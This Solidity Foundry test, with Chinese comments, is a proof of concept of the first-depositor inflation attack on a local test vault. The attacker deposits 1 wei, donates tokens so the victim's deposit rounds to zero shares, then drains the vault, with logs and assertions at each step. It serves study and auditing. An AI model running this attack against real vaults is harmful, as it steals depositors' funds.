// SPDX-License-Identifier: MIT
pragma solidity ^0.8.26;

import "forge-std/Test.sol";
import "forge-std/console.sol";

import "../../src/common/ERC20.sol";
import "../../src/vault_inflation_attack/Vault.sol";

/// @title VaultAttackTest —— 金库首次存款人通胀攻击（donation / inflation attack）PoC
/// @notice 完整复现攻击链：先存 1 wei 占位 → 直接向金库转账「注水」→ 后来者
///         deposit 的份额被向下取整为 0 → 攻击者凭 1 wei 份额取走全部资产。
/// @dev 使用 src/common/ERC20.sol 作为测试代币（带 public mint，便于发币）。
contract VaultAttackTest is Test {
    ERC20 token;
    Vault vault;

    address user0; // 攻击者
    address user1; // 受害者

    function setUp() public {
        token = new ERC20("MyToken", "MK", 18);
        vault = new Vault(address(token));

        user0 = address(1);
        user1 = address(2);

        // 两个用户各 200e18，并授权金库划转
        token.mint(user0, 200 ether);
        token.mint(user1, 200 ether);

        vm.prank(user0);
        token.approve(address(vault), type(uint256).max);
        vm.prank(user1);
        token.approve(address(vault), type(uint256).max);
    }

    /// @notice 攻击主流程
    /// @dev 攻击原理：
    ///      份额公式为 shares = amount * T / B（T=totalSupply, B=金库代币余额）。
    ///      当 T 只有 1 wei、B 被捐到 100e18+1 时，受害者存入 100e18 得到
    ///      shares = 100e18 * 1 / (100e18+1) = 0（向下取整），资产被金库吞掉；
    ///      随后攻击者用 1 wei 份额按比例取走全部 200e18+1。
    function testInflationAttack() public {
        // ---------- 步骤 1：攻击者存入 1 wei，成为首个存款人 ----------
        vm.prank(user0);
        vault.deposit(1);
        console.log("[1] user0 deposit 1 wei");
        console.log("    vault token balance:", token.balanceOf(address(vault)));
        console.log("    totalSupply:", vault.totalSupply());
        assertEq(vault.totalSupply(), 1, "first deposit mints 1:1 share");

        // ---------- 步骤 2：攻击者直接转账给金库「注水」，抬高单价 ----------
        // 注意：这是普通 transfer，不产生任何份额，但会改变计算公式里的 B
        vm.prank(user0);
        token.transfer(address(vault), 100 ether);
        console.log("[2] user0 donates 100e18 to vault");
        console.log("    vault token balance:", token.balanceOf(address(vault)));
        assertEq(token.balanceOf(address(vault)), 100 ether + 1);

        // ---------- 步骤 3：受害者正常存入 100e18 ----------
        vm.prank(user1);
        vault.deposit(100 ether);
        console.log("[3] user1 deposits 100e18");
        console.log("    user1 shares:", vault.balanceOf(user1));
        console.log("    totalSupply:", vault.totalSupply());
        console.log("    user1 token balance:", token.balanceOf(user1));

        // 攻击成功的关键证据：受害者份额为 0，且总份额没有增加
        assertEq(vault.balanceOf(user1), 0, "victim got ZERO shares");
        assertEq(vault.totalSupply(), 1, "totalSupply unchanged");
        assertEq(token.balanceOf(user1), 100 ether, "victim's 100e18 absorbed");

        // ---------- 步骤 4：攻击者赎回 1 wei 份额，取走全部资产 ----------
        vm.prank(user0);
        vault.withdraw(1);
        console.log("[4] user0 withdraws 1 wei share");
        console.log("    user0 token balance:", token.balanceOf(user0));
        console.log("    vault token balance:", token.balanceOf(address(vault)));

        // 攻击者初始 200e18，最终 300e18，净赚受害者存入的 100e18
        assertEq(token.balanceOf(user0), 300 ether, "attacker profits 100e18");
        assertEq(token.balanceOf(address(vault)), 0, "vault drained");
    }
}
